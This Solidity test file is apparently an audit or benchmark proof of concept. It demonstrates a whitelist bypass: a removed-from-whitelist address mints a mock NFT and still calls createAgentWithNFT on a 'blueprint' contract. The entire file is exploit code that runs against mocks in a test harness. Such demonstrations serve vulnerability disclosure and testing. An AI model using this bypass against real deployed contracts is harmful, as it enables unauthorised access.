// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_278_L06_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xA11CE);
        _attacker(attacker);

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(attacker, 1);

        blueprint.addWhitelistAddress(attacker);
        blueprint.deleteWhitelistAddress(attacker);
        assertFalse(blueprint.isWhitelistUser(attacker), "attacker should be non-whitelisted");

        bytes32 pid = keccak256("whitelistBypassProject");
        bytes memory data = abi.encodeWithSelector(
            blueprint.createAgentWithNFT.selector,
            pid,
            "base64Proposal",
            address(0),
            "serverURL",
            uint256(1)
        );

        vm.prank(attacker);
        bool ok = _bypass("nonWhitelistedCreatesAgent", address(blueprint), data);
        assertTrue(ok, "bypass failed");
        assertFalse(blueprint.isWhitelistUser(attacker), "attacker should remain non-whitelisted");
    }
}
